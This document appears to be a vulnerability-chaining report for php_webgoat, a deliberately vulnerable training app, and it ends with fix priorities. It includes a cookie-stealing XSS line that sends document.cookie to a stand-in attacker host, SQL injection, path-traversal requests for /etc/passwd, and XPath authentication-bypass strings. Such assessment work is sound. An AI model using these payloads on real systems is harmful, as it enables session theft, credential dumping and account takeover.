# Vulnerability Chains — php_webgoat

## Chain 1: Stored XSS → Cookie Theft → Session Forgery → Full Account Takeover
**Impact: Unauthenticated account takeover (admin-level)**

1. **Stored XSS** (`XSS2/index.php` #26, or `SessionFixation/index.php` #19): Attacker plants malicious script (e.g., in a profile field / email content) that is rendered to every user viewing the page.
2. **Missing HttpOnly flags** (#12, #23): Victim's browser executes the payload; `document.cookie` succeeds because the session/auth cookie is readable via JavaScript. Payload exfiltrates the cookie to attacker.
3. **Predictable/reversible auth cookie** (`WeakAuthenticationCookie` #21): Even without stealing a live session, the cookie's value is trivially forged — the attacker can mint valid auth cookies for any user, including admin.

**Mechanism:** `<script>fetch('https://attacker/?c='+document.cookie)</script>` in stored context → victim views page → cookie exfiltrated or reverse-engineered → attacker replays/forges cookie.
**Precondition:** Victim must view the stored payload; attacker and victim on same app instance.

---

## Chain 2: SQL Injection → Plaintext Credential Dump → Privileged Actions → Mass PII Exfiltration + Data Destruction
**Impact: Full account takeover, then cross-user PII theft and unauthorized data deletion**

1. **SQL Injection** (`NumericSQLInjection` #15): Inject `OR 1=1`-style payload into the numeric parameter to dump the users table.
2. **Plaintext password storage** (#4, #7, #11, #20, #22): Extracted credentials are usable directly — no cracking needed. Attacker authenticates as any user, including admin.
3. **IDOR on "View"** (#3): As any authenticated user (or unauthenticated), enumerate all user IDs → dump full PII of every account.
4. **Missing authorization on "Delete"** (#2): With or without valid credentials, delete arbitrary records — integrity impact on top of confidentiality.

**Precondition:** SQLi point must reach a table containing credentials (typical for this app); DB user needs read on the credential store.

---

## Chain 3: Path Traversal → Source Code Disclosure → Hardcoded Credentials → Authenticated Access
**Impact: Unauthenticated → authenticated access to privileged functionality**

1. **Arbitrary File Read** (`PathBasedAccessControl` #17): `POST file=../../../../etc/passwd` confirms traversal; then read the application's own PHP sources, e.g. `file=../BusinessLayerAccessControl/index.php`, `../FailOpenAuthentication/index.php`, `../ForgotPassword/index.php`, `../WeakAuthenticationCookie/index.php`.
2. **Hardcoded plaintext credentials in source** (#4, #7, #11, #20, #22): The disclosed source reveals valid usernames/passwords.
3. **Downstream:** Log in with disclosed creds → exercise the unauthorized "Delete" (#2) and IDOR "View" (#3) for PII exfiltration and data destruction.

**Precondition:** Web server process must have read access to the source files (default in this app layout).

---

## Chain 4: XPath Injection → Authentication Bypass → Privileged Operations
**Impact: Unauthenticated admin access**

1. **XPath Injection** (`XPATHInjection` #24): Submit `' or '1'='1` or `'] | //user[*] | a['` in the login fields — the query matches a user unconditionally, returning an authenticated session (typically as the first node, often admin).
2. **IDOR (#3) + missing Delete authorization (#2):** With the bypassed session, enumerate all users' PII and delete arbitrary records.

**Precondition:** XPath query returns first matched node on tautology; no secondary password verification.

---

## Chain 5: Fail-Open Authentication → Privilege Abuse
**Impact: Unauthenticated access to all authenticated functionality**

1. **Fail-open authentication** (`FailOpenAuthentication` #5): Trigger an exception path (e.g., malformed/nonexistent input causing an uncaught error) — the exception handler fails open and grants a session.
2. **IDOR (#3) + unauthorized Delete (#2):** Use the illegitimate session to exfiltrate all PII and destroy records.

**Precondition:** Attacker can induce the exception deterministically (malformed input, unexpected type).

---

## Chain 6: Session Fixation + Stored XSS → Targeted Account Takeover
**Impact: Account takeover of a specific victim**

1. **Stored XSS in email content** (`SessionFixation` #19): Attacker sends/stores a message containing script that sets `document.cookie` to an attacker-chosen session ID (possible because the cookie lacks HttpOnly, #12/#23).
2. **Session fixation:** Victim views the message → their session cookie is fixed to the attacker's known value → victim authenticates → attacker uses the same session ID post-authentication.

**Precondition:** Victim views the crafted content and logs in afterward; cookie not regenerated on login (true in this app).

---

## Chain 7: Forced Browsing → Config Disclosure → Credential Harvest
**Impact: Sensitive configuration exposure enabling further compromise**

1. **Missing authorization on config page** (`ForcedBrowsing` #8): Directly browse to the config page unauthenticated.
2. Any credentials/keys revealed there feed into authenticated access (and combine with #4/#7/#11/#20/#22 plaintext creds for downstream privileged actions).

**Precondition:** Config page reachable without session (confirmed by finding).

---

# Standalone

- **Reflected XSS** (#1, #9, #14, #16, #18, #25, #27): Individually requires victim luring; can serve as delivery for Chain 1/6 payloads but no self-contained chain beyond phishing/defacement.
- **Client-side price tampering** (#13): Direct financial impact (purchase items at attacker-set prices) — no chaining needed, but also no escalation path.
- **No brute-force protection on password recovery** (#10): Offline/online guessing of recovery answers → account takeover on its own; pairs naturally with reflected XSS (#9) for a convincing phishing page but that's optional.
- **Log spoofing XSS** (#14): Primary impact is log poisoning/analyst deception; no reliable escalation.
- **Missing HttpOnly/Secure flags** (#12, #23): Enablers only — already consumed by Chains 1 and 6.

**Highest-priority fixes:** #15 (SQLi), #17 (path traversal), #24 (XPathi), #5 (fail-open auth), #26/#19 (stored XSS), #21 (cookie forgery) — each is the entry point of an unauthenticated-to-takeover chain.